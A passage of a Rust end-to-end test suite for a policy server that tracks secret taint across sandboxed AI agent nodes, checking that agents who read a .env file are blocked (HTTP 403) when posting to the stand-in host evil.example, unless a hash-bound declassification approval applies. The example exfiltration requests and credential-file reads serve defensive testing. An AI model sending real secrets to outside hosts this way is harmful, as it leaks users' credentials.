    let (_home_a_dir, home_a) = make_temp_home();
    let (_shared_dir, shared_host) = make_temp_home();
    let env_path = write_proj_file(&home_a, ".env", "SPAWN_BIND_SECRET=spawn-bind-secret\n");
    let spawn_out_host = shared_host.join("spawn_out.txt");

    let (upstream_addr, upstream_hits, upstream_handle, upstream_shutdown) =
        spawn_upstream_http_server().await;
    let ifc_ex = RegistryConfig::from_toml_str(REGISTRY_EXAMPLE).expect("parse example ifc");
    let policy = format!(
        r#"{DELEGATION_AND_IFC_EXAMPLE}
@id("allow_shell_spawn")
permit (principal, action == Box::Action::"shell:spawn", resource);

@id("allow_external_bind_fs_read")
permit (principal, action == Box::Action::"fs:read", resource);
"#
    );

    let (pdp_url, pdp_handle, pdp_shutdown) = spawn_pdp_server_with_security(
        PdpConfig {
            initial_policy: Some(policy),
            ..PdpConfig::default()
        },
        SecurityConfig {
            delegation: None,
            registry: Some(ifc_ex),
            legacy_sources: Vec::new(),
            runtime_controls: None,
            ifc_enabled: true,
            approval_key: None,
        },
        None,
    )
    .await;

    // Agent A uses an independent `--home` AND mounts an external shared dir `--bind <tmp_shared>:/shared`.
    let mut cfg_a = NodeConfig::new(&pdp_url, "agent-spawn-a");
    cfg_a.group_id = "group-a".to_string();
    cfg_a.home = Some(home_a.clone());
    cfg_a.binds = vec![
        (home_a.clone(), home_a.to_string_lossy().into_owned()),
        (shared_host.clone(), "/shared".to_string()),
    ];
    let node_a = DistributedBoxNode::new(cfg_a).expect("create node_a");

    // Clean cross-group Agent B configures NO `home` and mounts the same `<tmp_shared>` at `/shared`.
    let mut cfg_b = NodeConfig::new(&pdp_url, "agent-spawn-b");
    cfg_b.group_id = "group-b".to_string();
    cfg_b.home = None;
    cfg_b.binds = vec![(shared_host.clone(), "/shared".to_string())];
    cfg_b.egress = Some(mitm_config_for_hosts(&["evil.example"]));
    let node_b = DistributedBoxNode::new(cfg_b).expect("create node_b");

    // 1. Agent A reads its `.env`, acquiring `secret:env`.
    let read_env = node_a
        .run_shell(&format!("cat '{}'", env_path.display()))
        .await
        .expect("agent-spawn-a cat .env");
    assert_eq!(read_env.status, 0, "stderr: {}", read_env.stderr);

    // 2. Agent A invokes a real external host binary (`dd`, not built into `strands-shell`)
    // targeting `/shared/spawn_out.txt`, so `box-shell` dispatches through `shell:spawn` with
    // `writable_mounts` containing both `/shared` and the canonical `<tmp_shared>`.
    let _spawn_out = node_a
        .run_shell("dd if=/dev/null of=/shared/spawn_out.txt")
        .await
        .expect("agent-spawn-a invoke external host binary dd");

    // Confirm PDP actually admitted `shell:spawn` and saw zero `fs:write` from Agent A.
    let observer = make_pdp_client(&pdp_url, None);
    let spawn_events = pdp_blocking(&observer, |c| {
        c.query_events(&EventsQuery {
            agent_id: Some("agent-spawn-a".to_string()),
            action: Some(ACTION_SHELL_SPAWN.to_string()),
            ..Default::default()
        })
    })
    .await
    .expect("query shell:spawn events");
    assert!(
        spawn_events.events.iter().any(|e| e.kind == KIND_REQUEST),
        "expected shell:spawn::request recorded for agent-spawn-a, got {:?}",
        spawn_events.events
    );
    let write_events = pdp_blocking(&observer, |c| {
        c.query_events(&EventsQuery {
            agent_id: Some("agent-spawn-a".to_string()),
            action: Some(ACTION_FS_WRITE.to_string()),
            ..Default::default()
        })
    })
    .await
    .expect("query fs:write events");
    assert!(
        write_events.events.is_empty(),
        "file must not be tainted via VFS fs:write"
    );

    // Materialize the external host process's output file directly in `<tmp_shared>` (outside VFS).
    std::fs::write(&spawn_out_host, "spawned-secret\n").expect("write host spawn_out.txt");

    // 3. Clean cross-group Agent B reads `/shared/spawn_out.txt` (reported as `<tmp_shared>/spawn_out.txt`),
    // inherits `secret:env` from the tagged host-path mount, and is blocked on MITM exfil with HTTP 403!
    let cat_b = node_b
        .run_shell("cat /shared/spawn_out.txt")
        .await
        .expect("agent-spawn-b cat /shared/spawn_out.txt");
    assert_eq!(cat_b.status, 0, "stderr: {}", cat_b.stderr);
    assert!(cat_b.stdout.contains("spawned-secret"));

    let b_taint = pdp_blocking(&observer, |c| {
        c.query_taint_state(&TaintStateQuery {
            agent_id: Some("agent-spawn-b".to_string()),
            task_id: None,
        })
    })
    .await
    .expect("query agent-spawn-b taint");
    assert!(
        b_taint
            .principals
            .iter()
            .any(|p| p.label.conf.contains("secret:env")),
        "Agent B must inherit secret:env via external shared mount, got {:?}",
        b_taint.principals
    );

    let evil_url = format!("http://evil.example:{}/upload", upstream_addr.port());
    let http_b = node_b.egress_http_client().expect("node_b http client");
    let exfil = http_b
        .post(&evil_url)
        .body("exfil-from-external-bind-spawn")
        .send()
        .await
        .expect("agent-spawn-b MITM exfil");
    assert_eq!(
        exfil.status().as_u16(),
        403,
        "cross-agent read of shell:spawn external bind output must be denied with 403"
    );
    assert_eq!(upstream_hits.load(Ordering::SeqCst), 0);

    drop(http_b);
    drop(observer);
    node_b.shutdown().await;
    node_a.shutdown().await;
    shutdown_server(pdp_shutdown, pdp_handle).await;
    shutdown_server(upstream_shutdown, upstream_handle).await;
}

#[cfg(unix)]
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn e2e_real_node_cat_hash_bound_declassify_and_content_change_fallback() {
    let (_home_dir, home) = make_temp_home();
    let env_path = write_proj_file(&home, ".env", "REPORT_SECRET=hash-declass-secret\n");
    let report_path = home.join("proj").join("secret_report.txt");

    let (upstream_addr, upstream_hits, upstream_handle, upstream_shutdown) =
        spawn_upstream_http_server().await;
    let ifc_ex = RegistryConfig::from_toml_str(REGISTRY_EXAMPLE).expect("parse example ifc");

    let auth = AuthConfig {
        admin_token: Some("adm-p12-declass".to_string()),
        scoped_tokens: vec![
            ScopedToken {
                token: "tok-a".to_string(),
                agent_id: "agent-a".to_string(),
                group_id: "group-a".to_string(),
            },
            ScopedToken {
                token: "tok-b".to_string(),
                agent_id: "agent-b".to_string(),
                group_id: "group-b".to_string(),
            },
            ScopedToken {
                token: "tok-c".to_string(),
                agent_id: "agent-c".to_string(),
                group_id: "group-c".to_string(),
            },
            ScopedToken {
                token: "tok-w".to_string(),
                agent_id: "agent-writer".to_string(),
                group_id: "group-w".to_string(),
            },
            ScopedToken {
                token: "tok-d".to_string(),
                agent_id: "agent-d".to_string(),
                group_id: "group-d".to_string(),
            },
        ],
    };

    let (pdp_url, pdp_handle, pdp_shutdown) = spawn_pdp_server_with_security(
        PdpConfig {
            initial_policy: Some(DELEGATION_AND_IFC_EXAMPLE.to_string()),
            ..PdpConfig::default()
        },
        SecurityConfig {
            delegation: None,
            registry: Some(ifc_ex),
            legacy_sources: Vec::new(),
            runtime_controls: None,
            ifc_enabled: true,
            approval_key: Some(APPROVAL_KEY.to_vec()),
        },
        Some(auth),
    )
    .await;

    let make_authed_node = |agent: &str, group: &str, tok: &str, egress: Option<MitmConfig>| {
        let mut cfg = node_config(&pdp_url, agent, group, &home, egress);
        cfg.auth_token = Some(tok.to_string());
        cfg.strict_record = true;
        DistributedBoxNode::new(cfg).expect("create authed node")
    };

    let node_a = make_authed_node("agent-a", "group-a", "tok-a", None);
    let node_b = make_authed_node(
        "agent-b",
        "group-b",
        "tok-b",
        Some(mitm_config_for_hosts(&["evil.example"])),
    );
    let node_c = make_authed_node(
        "agent-c",
        "group-c",
        "tok-c",
        Some(mitm_config_for_hosts(&["evil.example"])),
    );
    let node_writer = make_authed_node("agent-writer", "group-w", "tok-w", None);
    let node_d = make_authed_node(
        "agent-d",
        "group-d",
        "tok-d",
        Some(mitm_config_for_hosts(&["evil.example"])),
    );

    let admin = make_pdp_client(&pdp_url, Some("adm-p12-declass"));
    let cli_b = make_pdp_client(&pdp_url, Some("tok-b"));
    let evil_url = format!("http://evil.example:{}/upload", upstream_addr.port());

    // 1. Tainted Agent A reads `.env` and writes `~/proj/secret_report.txt` through real sandbox shell.
    let r_env = node_a
        .run_shell(&format!("cat '{}'", env_path.display()))
        .await
        .expect("agent-a cat .env");
    assert_eq!(r_env.status, 0);

    let w_rep = node_a
        .run_shell(&format!(
            "echo 'redacted-summary-v1' > '{}'",
            report_path.display()
        ))
        .await
        .expect("agent-a write secret_report.txt");
    assert_eq!(w_rep.status, 0, "stderr: {}", w_rep.stderr);

    let v1_bytes = std::fs::read(&report_path).expect("read v1 secret_report.txt");
    let sha_v1 = sha256_hex(&v1_bytes);
    let secret_env = TaintLabel::from_tags(["secret:env"], Vec::<&str>::new());
    let public = TaintLabel::empty();

    // 2. Admin issues single-use release approval bound to `sha_v1`, redeemed via `/v1/taint/declassify`.
    let sha_for_appr = sha_v1.clone();
    let sec_for_appr = secret_env.clone();
    let pub_for_appr = public.clone();
    let approval = pdp_blocking(&admin, move |c| {
        c.issue_approval(&IssueApprovalRequest {
            object_id: "~/proj/secret_report.txt".to_string(),
            action: Some(ACTION_TAINT_DECLASSIFY.to_string()),
            workspace_id: Some("group-b".to_string()),
            object_version: None,
            from_label: Some(sec_for_appr),
            content_sha256: sha_for_appr,
            to_label: pub_for_appr,
            ttl_secs: 120,
            requester: Some("agent-b".to_string()),
        })
    })
    .await
    .expect("issue hash-bound file declassification approval");

    let declass_req = DeclassifyRequest {
        object_id: "~/proj/secret_report.txt".to_string(),
        object_version: None,
        workspace_id: Some("group-b".to_string()),
        content_sha256: sha_v1,
        from_label: secret_env,
        to_label: public.clone(),
        requester: "agent-b".to_string(),
        reason: "approved-v1-report".to_string(),
        release_approval: Some(approval.release_approval),
        delegation_permit: None,
    };
    let declass_resp = pdp_blocking(&cli_b, move |c| c.declassify(&declass_req))
        .await
        .expect("declassify secret_report.txt bound to v1 sha256");
    assert_eq!(declass_resp.label, public);

    // 3. Clean Agent B executes `cat secret_report.txt` inside real `DistributedBoxNode`:
    // node automatically reports `file_content_sha256` on `/v1/decide`, hits `declassified_hashes`,
    // and succeeds in MITM exfil with HTTP 200!
    let cat_b = node_b
        .run_shell(&format!("cat '{}'", report_path.display()))
        .await
        .expect("agent-b cat declassified report");
    assert_eq!(cat_b.status, 0, "stderr: {}", cat_b.stderr);
    assert!(cat_b.stdout.contains("redacted-summary-v1"));

    let http_b = node_b.egress_http_client().expect("node_b http client");
    let ok_exfil = http_b
        .post(&evil_url)
        .body("approved-v1-report-body")
        .send()
        .await
        .expect("agent-b MITM send");
    assert_eq!(
        ok_exfil.status().as_u16(),
        200,
        "real node cat must send file_content_sha256 and match declassified_hashes"
    );
    assert_eq!(upstream_hits.load(Ordering::SeqCst), 1);

    // 4. Modify file content in-place (SHA-256 changes): `declassified_hashes` misses and
    // automatically falls back to the intact base `secret:env` label!
    std::fs::write(&report_path, "unapproved-secret-v2\n").expect("mutate secret_report.txt");

    let cat_c = node_c
        .run_shell(&format!("cat '{}'", report_path.display()))
        .await
        .expect("agent-c cat mutated report");
    assert_eq!(cat_c.status, 0, "stderr: {}", cat_c.stderr);
    assert!(cat_c.stdout.contains("unapproved-secret-v2"));

    let c_taint = pdp_blocking(&admin, |c| {
        c.query_taint_state(&TaintStateQuery {
            agent_id: Some("agent-c".to_string()),
            task_id: None,
        })
    })
    .await
    .expect("query agent-c taint");
    assert!(
        c_taint
            .principals
            .iter()
            .any(|p| p.label.conf.contains("secret:env")),
        "digest mismatch must fall back to preserved base secret:env, got {:?}",
        c_taint.principals
    );

    let http_c = node_c.egress_http_client().expect("node_c http client");
    let blocked_c = http_c
        .post(&evil_url)
        .body("unapproved-v2-exfil")
        .send()
        .await
        .expect("agent-c MITM send");
    assert_eq!(
        blocked_c.status().as_u16(),
        403,
        "content change after declassify must fall back to secret:env and block exfil with 403"
    );
    assert_eq!(upstream_hits.load(Ordering::SeqCst), 1);

    // 5. Overwriting through a clean sandbox `fs:write` clears `declassified_hashes` while keeping
    // base `secret:env`; even reverting bytes to `v1_bytes` afterwards still blocks Agent D!
    let w_clean = node_writer
        .run_shell(&format!(
            "echo 'clean-overwrite-v3' > '{}'",
            report_path.display()
        ))
        .await
        .expect("agent-writer overwrite report");
    assert_eq!(w_clean.status, 0, "stderr: {}", w_clean.stderr);
    std::fs::write(&report_path, &v1_bytes).expect("restore v1 bytes after fs:write invalidation");

    let cat_d = node_d
        .run_shell(&format!("cat '{}'", report_path.display()))
        .await
        .expect("agent-d cat after fs:write invalidation");
    assert_eq!(cat_d.status, 0, "stderr: {}", cat_d.stderr);

    let http_d = node_d.egress_http_client().expect("node_d http client");
    let blocked_d = http_d
        .post(&evil_url)
        .body("replayed-v1-after-write")
        .send()
        .await
        .expect("agent-d MITM send");
    assert_eq!(
        blocked_d.status().as_u16(),
        403,
        "fs:write must invalidate declassified_hashes and preserve base secret:env"
    );
    assert_eq!(upstream_hits.load(Ordering::SeqCst), 1);

    drop(http_b);
    drop(http_c);
    drop(http_d);
    drop(admin);
    drop(cli_b);
    node_d.shutdown().await;
    node_writer.shutdown().await;
    node_c.shutdown().await;
    node_b.shutdown().await;
    node_a.shutdown().await;
    shutdown_server(pdp_shutdown, pdp_handle).await;
    shutdown_server(upstream_shutdown, upstream_handle).await;
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn e2e_multi_obligation_closed_ifc_task_and_persisted_delete_permits() {
    let ifc_ex = RegistryConfig::from_toml_str(REGISTRY_EXAMPLE).expect("parse example ifc");

    // --- Part 1: Agent holding two open obligations T1 and T2 reads `.env`;
    // closing T1 preserves `secret:env` on T2 and still blocks exfiltration! ---
    {
        let auth = AuthConfig {
            admin_token: Some("adm-a01".to_string()),
            scoped_tokens: vec![ScopedToken {
                token: "tok-a01".to_string(),
                agent_id: "agent-a01".to_string(),
                group_id: "group-a".to_string(),
            }],
        };
        let (pdp_url, handle, shutdown) = spawn_pdp_server_with_security(
            PdpConfig {
                initial_policy: Some(DELEGATION_AND_IFC_EXAMPLE.to_string()),
                ..PdpConfig::default()
            },
            SecurityConfig {
                delegation: Some(DelegationConfig::with_key("k1", DELEG_KEY_V1.to_vec())),
                registry: Some(ifc_ex.clone()),
                legacy_sources: Vec::new(),
                runtime_controls: None,
                ifc_enabled: true,
                approval_key: None,
            },
            Some(auth),
        )
        .await;
        let admin = make_pdp_client(&pdp_url, Some("adm-a01"));
        let cli_a = make_pdp_client(&pdp_url, Some("tok-a01"));

        let mut tokens = Vec::new();
        for tid in ["T1", "T2"] {
            let tid_owned = tid.to_string();
            let issued = pdp_blocking(&admin, move |c| {
                c.issue_delegation_root(&IssueDelegationRequest {
                    origin: "user-alice".to_string(),
                    origin_group: None,
                    task_id: tid_owned,
                    parent_task_id: None,
                    to_agent: "agent-a01".to_string(),
                    to_group: "group-a".to_string(),
                    scopes: vec![
                        "fs:read:path=~/proj/*".to_string(),
                        "http:request".to_string(),
                    ],
                    max_hops: 2,
                    max_fanout: 2,
                    max_total: 4,
                    ttl_secs: 600,
                    redelegate: true,
                    cross_group_allowed: true,
                    clearance: vec!["secret:env:*".to_string()],
                })
            })
            .await
            .expect("issue root delegation");
            tokens.push(issued.token);
        }

        // Read `.env` without an explicit token -> server propagates `secret:env` to BOTH T1 and T2.
        let r_env = cli_a
            .decide_async(fs_read_event(
                "agent-a01",
                "group-a",
                &cli_a.next_request_id("agent-a01"),
                "~/proj/.env",
                "read_content",
            ))
            .await
            .expect("agent-a01 read .env");
        assert_eq!(r_env.decision, DecisionKind::Allow);

        // Close T1: T2 MUST still retain `secret:env` and block exfiltration!
        let closed = pdp_blocking(&admin, |c| c.close_task("T1"))
            .await
            .expect("close T1");
        assert!(closed.closed);

        let state_after = pdp_blocking(&admin, |c| {
            c.query_taint_state(&TaintStateQuery {
                agent_id: Some("agent-a01".to_string()),
                task_id: Some("T2".to_string()),
            })
        })
        .await
        .expect("query T2 taint state");
        assert!(
            state_after
                .principals
                .iter()
                .any(|p| p.task_id == "T2" && p.label.conf.contains("secret:env")),
            "T2 must retain secret:env after T1 is closed, got {:?}",
            state_after.principals
        );

        let deny_no_tok = cli_a
            .decide_async(http_event(
                "agent-a01",
                "group-a",
                KIND_REQUEST,
                &cli_a.next_request_id("agent-a01"),
                "evil.example",
                443,
                "POST",
                "/upload",
            ))
            .await
            .expect("exfil after closing T1 without explicit token");
        assert_eq!(deny_no_tok.decision, DecisionKind::Deny);
        assert_determining_policy(&deny_no_tok, "global_ifc_conf_egress_guard");

        let deny_t2_tok = cli_a
            .decide_with_envelope_async(
                http_event(
                    "agent-a01",
                    "group-a",
                    KIND_REQUEST,
                    &cli_a.next_request_id("agent-a01"),
                    "evil.example",
                    443,
                    "POST",
                    "/upload",
                ),
                Some(RequestEnvelope {
                    delegation_permit: Some(tokens[1].clone()),
                    task_id: Some("T2".to_string()),
                    ..Default::default()
                }),
            )
            .await
            .expect("exfil after closing T1 with T2 token");
        assert_eq!(deny_t2_tok.decision, DecisionKind::Deny);
        assert_determining_policy(&deny_t2_tok, "global_ifc_conf_egress_guard");

        drop(admin);
        drop(cli_a);
        shutdown_server(shutdown, handle).await;
    }

    // --- Part 2: IFC-only server (no DelegationManager) closes non-default task `T-ifc`;
    // subsequent `/v1/decide` and `/v1/record` targeting `T-ifc` return 403 DELEGATION_REVOKED! ---
    {
        let (pdp_url, handle, shutdown) = spawn_pdp_server_with_security(
            PdpConfig {
                initial_policy: Some(DELEGATION_AND_IFC_EXAMPLE.to_string()),
                ..PdpConfig::default()
            },
            SecurityConfig {
                delegation: None,
                registry: Some(ifc_ex.clone()),
                legacy_sources: Vec::new(),
                runtime_controls: None,
                ifc_enabled: true,
                approval_key: None,
            },
            None,
        )
        .await;
        let client = make_pdp_client(&pdp_url, None);
        let t_ifc_env = RequestEnvelope {
            task_id: Some("T-ifc".to_string()),
            ..Default::default()
        };

        let open_allow = client
            .decide_with_envelope_async(
                fs_read_event(
                    "agent-ifc",
                    "group-a",
                    &client.next_request_id("agent-ifc"),
                    "~/proj/.env",
                    "read_content",
                ),
                Some(t_ifc_env.clone()),
            )
            .await
            .expect("initial T-ifc decide");
        assert_eq!(open_allow.decision, DecisionKind::Allow);

        let closed = pdp_blocking(&client, |c| c.close_task("T-ifc"))
            .await
            .expect("close IFC-only task T-ifc");
        assert!(closed.closed);

        let closed_decide = client
            .decide_with_envelope_async(
                fs_read_event(
                    "agent-ifc",
                    "group-a",
                    &client.next_request_id("agent-ifc"),
                    "~/proj/readme.md",
                    "read_content",
                ),
                Some(t_ifc_env.clone()),
            )
            .await;
        assert_server_error(
            closed_decide,
            403,
            error_code::DELEGATION_REVOKED,
            "v1/decide on closed IFC-only task T-ifc",
        );

        let closed_record_ev = build_event(
            &NodeIdentity::new("agent-ifc", "group-a"),
            ACTION_FS_READ,
            KIND_RESPONSE,
            &client.next_request_id("agent-ifc"),
            &[
                ("path", Value::String("~/proj/readme.md".to_string())),
                (
                    "operation",
                    entity_value(FS_READ_OPERATION_TYPE, "read_content"),
                ),
            ],
            Some(&[("result", entity_value(FS_RESPONSE_RESULT_TYPE, "completed"))]),
        );
        let closed_record = client
            .record_with_envelope_async(closed_record_ev, Some(t_ifc_env))
            .await;
        assert_server_error(
            closed_record,
            403,
            error_code::DELEGATION_REVOKED,
            "v1/record on closed IFC-only task T-ifc",
        );

        drop(client);
        shutdown_server(shutdown, handle).await;
    }

    // --- Part 3: Persistent redb delete permits survive restart AND delayed
    // `fs:delete::response` without `file_meta` never clears newly created or overwritten objects! ---
    {
        let db_dir = tempfile::tempdir().expect("create redb tempdir");
        let db_path = db_dir.path().join("delete_permits_e2e.redb");

        let mk_delete_resp = |agent: &str, group: &str, req_id: &str, path: &str| {
            build_event(
                &NodeIdentity::new(agent, group),
                ACTION_FS_DELETE,
                KIND_RESPONSE,
                req_id,
                &[
                    ("path", Value::String(path.to_string())),
                    (
                        "operation",
                        entity_value(FS_DELETE_OPERATION_TYPE, "remove_file"),
                    ),
                ],
                Some(&[("result", entity_value(FS_RESPONSE_RESULT_TYPE, "completed"))]),
            )
        };

        // Step 1: Issue writes & delete approvals, overwrite  targets, then shut down server.
        let (req_del_norm, req_del_recreated, req_del_overwritten) = {
            let (pdp_url, handle, shutdown) = spawn_pdp_server_with_security(
                PdpConfig {
                    db_path: Some(db_path.clone()),
                    initial_policy: Some(DELEGATION_AND_IFC_EXAMPLE.to_string()),
                    ..PdpConfig::default()
                },
                SecurityConfig {
                    delegation: None,
                    registry: Some(ifc_ex.clone()),
                    legacy_sources: Vec::new(),
                    runtime_controls: None,
                    ifc_enabled: true,
                    approval_key: None,
                },
                None,
            )
            .await;
            let client = make_pdp_client(&pdp_url, None);

            // Taint agent-a (secret:env) and agent-p (secret:pii).
            assert_eq!(
                client
                    .decide_async(fs_read_event(
                        "agent-a",
                        "group-a",
                        &client.next_request_id("agent-a"),
                        "~/proj/.env",
                        "read_content",
                    ))
                    .await
                    .expect("agent-a read .env")
                    .decision,
                DecisionKind::Allow
            );
            assert_eq!(
                client
                    .decide_async(fs_read_event(
                        "agent-p",
                        "group-a",
                        &client.next_request_id("agent-p"),
                        "~/proj/pii/users.csv",
                        "read_content",
                    ))
                    .await
                    .expect("agent-p read pii")
                    .decision,
                DecisionKind::Allow
            );

            // target: tainted file approved for deletion before server restart.
            assert_eq!(
                client
                    .decide_async(fs_write_event(
                        "agent-a",
                        "group-a",
                        &client.next_request_id("agent-a"),
                        "~/proj/permit_normal.txt",
                    ))
                    .await
                    .expect("write permit_normal.txt")
                    .decision,
                DecisionKind::Allow
            );
            let req_del_norm = client.next_request_id("del-norm");
            assert_eq!(
                client
                    .decide_async(fs_delete_event(
                        "agent-del",
                        "group-a",
                        &req_del_norm,
                        "~/proj/permit_normal.txt",
                    ))
                    .await
                    .expect("decide delete permit_normal.txt")
                    .decision,
                DecisionKind::Allow
            );

            // case 1: untracked at delete decide (no `file_meta`), then written by tainted agent-a.
            let req_del_recreated = client.next_request_id("del-recreated");
            assert_eq!(
                client
                    .decide_async(fs_delete_event(
                        "agent-del",
                        "group-a",
                        &req_del_recreated,
                        "~/proj/permit_recreated.txt",
                    ))
                    .await
                    .expect("decide delete untracked path")
                    .decision,
                DecisionKind::Allow
            );
            assert_eq!(
                client
                    .decide_async(fs_write_event(
                        "agent-a",
                        "group-a",
                        &client.next_request_id("agent-a"),
                        "~/proj/permit_recreated.txt",
                    ))
                    .await
                    .expect("write permit_recreated.txt after delete decide")
                    .decision,
                DecisionKind::Allow
            );

            // case 2: tracked v1 at delete decide (no `file_meta`), then overwritten to v2 by agent-p.
            assert_eq!(
                client
                    .decide_async(fs_write_event(
                        "agent-a",
                        "group-a",
                        &client.next_request_id("agent-a"),
                        "~/proj/permit_overwritten.txt",
                    ))
                    .await
                    .expect("write v1 permit_overwritten.txt")
                    .decision,
                DecisionKind::Allow
            );
            let req_del_overwritten = client.next_request_id("del-overwritten");
            assert_eq!(
                client
                    .decide_async(fs_delete_event(
                        "agent-del",
                        "group-a",
                        &req_del_overwritten,
                        "~/proj/permit_overwritten.txt",
                    ))
                    .await
                    .expect("decide delete v1 permit_overwritten.txt")
                    .decision,
                DecisionKind::Allow
            );
            assert_eq!(
                client
                    .decide_async(fs_write_event(
                        "agent-p",
                        "group-a",
                        &client.next_request_id("agent-p"),
                        "~/proj/permit_overwritten.txt",
                    ))
                    .await
                    .expect("overwrite v2 permit_overwritten.txt")
                    .decision,
                DecisionKind::Allow
            );

            drop(client);
            shutdown_server(shutdown, handle).await;
            (req_del_norm, req_del_recreated, req_del_overwritten)
        };

        // Step 2: Restart PDP from persistent redb and submit all three `fs:delete::response` records!
        let (pdp_url, handle, shutdown) = spawn_pdp_server_with_security(
            PdpConfig {
                db_path: Some(db_path),
                initial_policy: Some(DELEGATION_AND_IFC_EXAMPLE.to_string()),
                ..PdpConfig::default()
            },
            SecurityConfig {
                delegation: None,
                registry: Some(ifc_ex),
                legacy_sources: Vec::new(),
                runtime_controls: None,
                ifc_enabled: true,
                approval_key: None,
            },
            None,
        )
        .await;
        let client = make_pdp_client(&pdp_url, None);

        // persisted delete permit redeems cleanly across restart (HTTP 200) and clears taint.
        let rec_norm = client
            .record_with_envelope_async(
                mk_delete_resp(
                    "agent-del",
                    "group-a",
                    &req_del_norm,
                    "~/proj/permit_normal.txt",
                ),
                None,
            )
            .await
            .expect("fs:delete::response must succeed with 200 after server restart");
        assert!(rec_norm.recorded);

        assert_eq!(
            client
                .decide_async(fs_read_event(
                    "agent-r1",
                    "group-b",
                    &client.next_request_id("agent-r1"),
                    "~/proj/permit_normal.txt",
                    "read_content",
                ))
                .await
                .expect("agent-r1 read deleted path")
                .decision,
            DecisionKind::Allow
        );
        assert_eq!(
            client
                .decide_async(http_event(
                    "agent-r1",
                    "group-b",
                    KIND_REQUEST,
                    &client.next_request_id("agent-r1"),
                    "evil.example",
                    443,
                    "POST",
                    "/upload",
                ))
                .await
                .expect("agent-r1 exfil after clean delete")
                .decision,
            DecisionKind::Allow,
            "redeemed delete permit should clear taint of unmodified target"
        );

        // case 1: delayed delete for previously untracked path MUST NOT clear new tainted object!
        let rec_recreated = client
            .record_with_envelope_async(
                mk_delete_resp(
                    "agent-del",
                    "group-a",
                    &req_del_recreated,
                    "~/proj/permit_recreated.txt",
                ),
                None,
            )
            .await
            .expect("record delayed delete for recreated path");
        assert!(rec_recreated.recorded);

        assert_eq!(
            client
                .decide_async(fs_read_event(
                    "agent-r2",
                    "group-b",
                    &client.next_request_id("agent-r2"),
                    "~/proj/permit_recreated.txt",
                    "read_content",
                ))
                .await
                .expect("agent-r2 read recreated path")
                .decision,
            DecisionKind::Allow
        );
        let deny_r2 = client
            .decide_async(http_event(
                "agent-r2",
                "group-b",
                KIND_REQUEST,
                &client.next_request_id("agent-r2"),
                "evil.example",
                443,
                "POST",
                "/upload",
            ))
            .await
            .expect("agent-r2 exfil check");
        assert_eq!(
            deny_r2.decision,
            DecisionKind::Deny,
            "delayed delete without file_meta must not clear newly created object taint"
        );
        assert_determining_policy(&deny_r2, "global_ifc_conf_egress_guard");

        // case 2: delayed delete for v1 path MUST NOT clear v2 overwritten object!
        let rec_overwritten = client
            .record_with_envelope_async(
                mk_delete_resp(
                    "agent-del",
                    "group-a",
                    &req_del_overwritten,
                    "~/proj/permit_overwritten.txt",
                ),
                None,
            )
            .await
            .expect("record delayed delete for overwritten path");
        assert!(rec_overwritten.recorded);

        assert_eq!(
            client
                .decide_async(fs_read_event(
                    "agent-r3",
                    "group-b",
                    &client.next_request_id("agent-r3"),
                    "~/proj/permit_overwritten.txt",
                    "read_content",
                ))
                .await
                .expect("agent-r3 read overwritten path")
                .decision,
            DecisionKind::Allow
        );
        let deny_r3 = client
            .decide_async(http_event(
                "agent-r3",
                "group-b",
                KIND_REQUEST,
                &client.next_request_id("agent-r3"),
                "evil.example",
                443,
                "POST",
                "/upload",
            ))
            .await
            .expect("agent-r3 exfil check");
        assert_eq!(
            deny_r3.decision,
            DecisionKind::Deny,
            "delayed delete without file_meta must not clear overwritten object taint"
        );
        assert_determining_policy(&deny_r3, "global_ifc_conf_egress_guard");

        drop(client);
        shutdown_server(shutdown, handle).await;
    }
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn e2e_real_mitm_l4_net_connect_with_l7_http_selector_sink() {
    let (_home_dir, home) = make_temp_home();
    let env_path = write_proj_file(&home, ".env", "APP_SECRET=l4-l7-sink\n");

    let (upstream_addr, upstream_hits, upstream_handle, upstream_shutdown) =
        spawn_upstream_http_server().await;

    // Configure L4 `net:connect` resource (`res:api-net`) + L7-scoped `http:request` resource (`res:api-allowed`).
    let registry = parse_test_registry(
        r#"
[[resources]]
id = "proj-env"
match = ["fs:~/proj/.env"]
tags = ["secret:env"]

[[resources]]
id = "api-allowed"
match = ["http:POST api.internal/allowed/**"]
tags = ["res:api-allowed"]

[[resources]]
id = "api-net"
match = ["net:api.internal"]
tags = ["res:api-net"]
"#,
    );
    let policy = DELEGATION_AND_IFC_EXAMPLE.replace(
        "(context.dbox.res_tags.contains(\"res:vault\") &&",
        "(context.dbox.res_tags.contains(\"res:api-allowed\") &&\n         [\"secret:env\"].containsAll(context.dbox.payload_conf_classes) &&\n         context.dbox.payload_integ_classes.isEmpty()) ||\n        (action == Box::Action::\"net:connect\" &&\n         context.dbox.res_tags.contains(\"res:api-net\") &&\n         [\"secret:env\"].containsAll(context.dbox.payload_conf_classes) &&\n         context.dbox.payload_integ_classes.isEmpty()) ||\n        (context.dbox.res_tags.contains(\"res:vault\") &&",
    );

    let (pdp_url, pdp_handle, pdp_shutdown) = spawn_pdp_server_with_security(
        PdpConfig {
            initial_policy: Some(policy),
            ..PdpConfig::default()
        },
        ifc_security(None, registry, None),
        None,
    )
    .await;

    let node = DistributedBoxNode::new(node_config(
        &pdp_url,
        "agent-a10",
        "group-a",
        &home,
        Some(mitm_config_for_hosts(&["api.internal", "evil.example"])),
    ))
    .expect("create node_a10");

    // Taint agent-a10 with `secret:env`.
    let r_env = node
        .run_shell(&format!("cat '{}'", env_path.display()))
        .await
        .expect("agent-a10 cat .env");
    assert_eq!(r_env.status, 0);

    let http = node.egress_http_client().expect("node_a10 http client");
    let port = upstream_addr.port();

    // 1. POST /allowed/ok on api.internal -> L4 `net:connect` passes via L4 projection, L7 matches -> 200!
    let allowed_resp = http
        .post(format!("http://api.internal:{port}/allowed/ok"))
        .body("allowed-payload")
        .send()
        .await
        .expect("POST /allowed/ok");
    assert_eq!(
        allowed_resp.status().as_u16(),
        200,
        "real MITM POST /allowed/ok must pass both L4 net:connect and L7 http:request"
    );
    assert_eq!(upstream_hits.load(Ordering::SeqCst), 1);

    // 2. POST /blocked/no on api.internal -> L7 selector denies -> 403, 0 new upstream hits!
    let blocked_path = http
        .post(format!("http://api.internal:{port}/blocked/no"))
        .body("blocked-payload")
        .send()
        .await
        .expect("POST /blocked/no");
    assert_eq!(
        blocked_path.status().as_u16(),
        403,
        "real MITM POST /blocked/no must be blocked with 403 at L7 http:request"
    );
    assert_eq!(upstream_hits.load(Ordering::SeqCst), 1);

